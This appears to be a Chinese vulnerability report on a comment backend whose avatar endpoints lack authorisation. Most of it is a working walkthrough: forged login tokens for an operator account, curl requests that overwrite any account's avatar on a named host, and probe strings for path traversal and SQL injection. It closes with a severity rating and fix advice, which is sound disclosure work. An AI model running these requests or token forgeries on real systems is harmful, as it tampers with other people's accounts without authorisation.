# lgyPl_v2 评论后端 getFace.html / setFace.html 未授权头像面（unauthorized）

## 原理

评论后端两个 JSONP 接口鉴权失配：

- `GET /com/getFace.html` 完全无鉴权，返回**平台级全局头像库**（154 条 CDN URL、13952 字节）；`site_id` / `id` / `page` 参数全部被忽略，任意值返回逐字节相同响应。
- `POST /com/setFace.html` 的鉴权只到「`k` 能 base64 解码出一个**存在的账号名**」：不校验 `islogin`、不校验 `site_id` 归属或存在性。服务端按正则截取 `avatar_(\d+)` 查头像表，把该条 `url` 复制进目标账号的 `userpic`。
- com1 / com2 共享同一账号库与同一头像表，写入全局可见。

配合 login_key / ck 可离线伪造的缺陷（无签名、时间戳位不校验），攻击者不需要口令、不需要登录、不需要注册，即可匿名改写任意账号（含平台运营号、已失效账号）的公开头像。

## 影响

1. 任意账号 userpic 被匿名越权写入，所有租户与读者侧同步可见。
2. 未授权资产枚举 + 后台上传目录命名制度泄露：一次 GET 得到 154 条完整 CDN URL，可归纳出 `upload/epy/2021/10/14/<13位hash>`（早期）与 `upload/epy/img/202608/<32位hex>`（2026-08 新批次，无扩展名）。`/com/` 下 22 个 upload/face/addFace 类控制器名恒回空串，上传端点在 `/com/` 之外。
3. 定级 low 的理由：读侧本来是公开头像；写侧仅单字段、可逆、不影响会话与 role。

## 前置

必须 iPhone UA（桌面 UA 全 403），且必须带一个能解码出存在账号名的 `k`：

```
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1'
```

示例目标账号：平台运营号 `监督员`，按 login_key 伪造法（字符@位置→4 字节映射，见 lgyPl login_key 条目）：

```
监@1=6b9aa9b3  督@2=676b649b  员@3=96bfaabb
token = 6b9aa9b3 676b649b 96bfaabb
k     = base64url("9999999999" + token) = OTk5OTk5OTk5OWuaqbNna2Sblr-quw==
ck    = base64url("0000000000" + token) = MDAwMDAwMDAwMGuaqbNna2Sblr-quw==
```

`site_id` 可任意填合法数字（不校验归属）。

## 1) 无凭据拉全平台头像库

```
curl -s -m 20 -A "$UA" 'https://com1.4e24pfudeip-8.com/com/getFace.html?callback=.'
```

```
HTTP/1.1 200 OK
content-type: application/javascript; charset=utf-8

.("msg":"success","code":0,"data":[{"id":166,"url":"https://daai05.chypqpfc.dzjunk.com/upload/epy/img/202608/ef54a07afc97c433339ec4088cea7bef"}, ...共 154 条...])
```

无 Cookie、无 `k`/`ck`、连 `site_id` 都不带。把 `site_id` 换成 `88`/`0`/`507`/`999999`/空，或加 `id=166`/`id=1`/`page=2`/`limit=1`/`site_id[]=320`，响应逐字节相同（md5 均为 `eeb4f3c43647ce067edeba58b64a21eb`）。

## 2) 记录改前基线

```
curl -s -m 20 -A "$UA" \
  'https://com1.4e24pfudeip-8.com/com/state.html?callback=.&id=320&ck=MDAwMDAwMDAwMGuaqbNna2Sblr-quw=='
# → .("msg":"success","code":0,"data":{"username":"监督员","userpic":"https://daai05.../upload/epy/2021/06/24/60d3fefef29be","role":0,"islogin":1})
```

## 3) 写头像

```
curl -s -m 20 -A "$UA" -X POST \
  --data-urlencode 'image=avatar_166' --data-urlencode 'site_id=320' \
  --data-urlencode 'k=OTk5OTk5OTk5OWuaqbNna2Sblr-quw==' \
  'https://com1.4e24pfudeip-8.com/com/setFace.html?callback=.'
# → .("msg":"更新成功","code":0,"data":"")
```

## 4) 回读验证

同一 `ck` 再请求 state，`userpic` 已变为 `https://daai05.../upload/epy/img/202608/ef54a07afc97c433339ec4088cea7bef`，`islogin` 仍为 1。

## 5) 越权性附加验证

- 跨租户：`site_id=88`、`1`、`-1`、`999999` 用同一账号的 k 全部 `code:0`。
- 已失效账号：`蓝之狐`（`islogin:0`）的 k 写入成功 → 证明鉴权不看登录态。
- 阴性对照：杜撰账号 `监督狐` → 失败。
- com2 写入、com1 读出同步一致 → 同一后端全局字段。

## 6) 参数形态（重要）

以下全部 `code:1` / 更新失败：

| image 取值 | 结果 |
|---|---|
| `https://daai02.../static/404/images/404.png`（完整 URL） | 失败 |
| `../../etc/passwd`（路径穿越） | 失败 |
| `166`（裸 id） | 失败 |
| `AVATAR_166`（大写前缀） | 失败 |
| `avatar_166x`、`avatar_166'` | 成功 |
| `avatar_166' and sleep(3)--` | 成功且无延时（非拼接 SQLi，正则截取） |

## 判据 / 失败原因

成立：getFace 无凭据返回全量列表 + setFace `code:0` + state.userpic 实际改变（阴性对照失败）。

失败原因：桌面 UA 403；`image` 形态不对（只认 `avatar_<数字>`）；k 解码出的账号不存在；k 中某字符不在 token 映射表导致整体解不出。

## 修复建议

getFace 用不到租户过滤就直接公开没问题；setFace 应校验 `k` 对应账号的会话有效性、`site_id` 归属，并对 `image` 做白名单校验。